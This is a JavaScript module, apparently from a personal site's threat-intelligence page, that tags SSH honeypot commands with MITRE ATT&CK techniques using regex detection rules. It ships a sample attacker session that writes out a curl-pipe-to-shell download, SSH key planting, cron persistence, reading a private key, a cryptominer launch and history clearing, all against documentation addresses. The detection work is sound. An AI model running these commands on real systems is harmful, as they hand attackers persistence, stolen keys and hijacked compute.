// SPDX-FileCopyrightText: Copyright the personal-site contributors
// SPDX-License-Identifier: MIT

// SSH session → ATT&CK (Threat Intel project page) — pure logic.
// A simplified version of the sensor's rule: each technique comes from a
// clear command pattern; with no clear pattern, no technique (never a guess).
// MITRE ATT&CK Enterprise IDs and names (v20.2: Defense Evasion was split
// into Stealth and Defense Impairment).

export const TACTICS = [
  { id: 'TA0002', name: 'Execution' },
  { id: 'TA0003', name: 'Persistence' },
  { id: 'TA0005', name: 'Stealth' },
  { id: 'TA0112', name: 'Defense Impairment' },
  { id: 'TA0006', name: 'Credential Access' },
  { id: 'TA0007', name: 'Discovery' },
  { id: 'TA0011', name: 'Command and Control' },
  { id: 'TA0040', name: 'Impact' },
];

const RULES = [
  { id: 'T1082', name: 'System Information Discovery', tactic: 'TA0007', re: /\buname\s+-\w*a|\/proc\/cpuinfo\b|\blscpu\b|\bnproc\b/ },
  { id: 'T1105', name: 'Ingress Tool Transfer', tactic: 'TA0011', re: /\b(?:wget|curl|tftp)\b[^|;]*\b(?:https?|ftp|tftp):\/\// },
  { id: 'T1059.004', name: 'Unix Shell', tactic: 'TA0002', re: /\|\s*(?:ba|da|z)?sh\b(?!\S)|\b(?:ba)?sh\s+-c\b/ },
  { id: 'T1222.002', name: 'Linux and Mac Permissions', tactic: 'TA0112', re: /\bchmod\s+(?:[ugoa]*\+[rwx]+|[0-7]{3,4})\s/ },
  { id: 'T1098.004', name: 'SSH Authorized Keys', tactic: 'TA0003', re: /authorized_keys2?\b/ },
  { id: 'T1053.003', name: 'Cron', tactic: 'TA0003', re: /\bcrontab\b|\/etc\/cron/ },
  { id: 'T1552.004', name: 'Private Keys', tactic: 'TA0006', re: /\.ssh\/id_(?:rsa|dsa|ecdsa|ed25519)\b(?!\.pub)/ },
  { id: 'T1496', name: 'Resource Hijacking', tactic: 'TA0040', re: /\b(?:xmrig|minerd|cpuminer)\b|stratum\+tcp:\/\// },
  { id: 'T1070.003', name: 'Clear Command History', tactic: 'TA0005', re: /\bhistory\s+-c\b|\.bash_history\b|\bunset\s+HISTFILE\b/ },
];

/**
 * The techniques a command shows, in rule order, without repeats.
 * @param {string} command
 * @returns {{ id: string, name: string, tactic: string }[]}
 */
export function techniquesFor(command) {
  const cmd = String(command ?? '');
  return RULES.filter((r) => r.re.test(cmd)).map(({ id, name, tactic }) => ({ id, name, tactic }));
}

/**
 * The sample session: typical commands of what an SSH honeypot catches, with
 * documentation addresses (RFC 5737, 203.0.113.0/24) and a fake key.
 */
export const SESSION = [
  'uname -a',
  'cat /proc/cpuinfo | grep name | wc -l',
  'cd /tmp; ls -la',
  'wget http://203.0.113.7/x.sh',
  'chmod +x x.sh',
  'curl -s http://203.0.113.7/k | sh',
  'echo "ssh-rsa AAAAB3Nza…demo" >> ~/.ssh/authorized_keys',
  '(crontab -l; echo "*/5 * * * * /tmp/x.sh") | crontab -',
  'cat ~/.ssh/id_rsa',
  './xmrig -o stratum+tcp://203.0.113.9:3333 -B',
  'history -c',
];

/** Count per tactic (for the mini-matrix), in TACTICS order. */
export function tacticTally(commands) {
  const seen = new Map(TACTICS.map((t) => [t.id, new Set()]));
  for (const c of commands) for (const t of techniquesFor(c)) seen.get(t.tactic)?.add(t.id);
  return TACTICS.map((t) => ({ ...t, techniques: [...seen.get(t.id)] }));
}
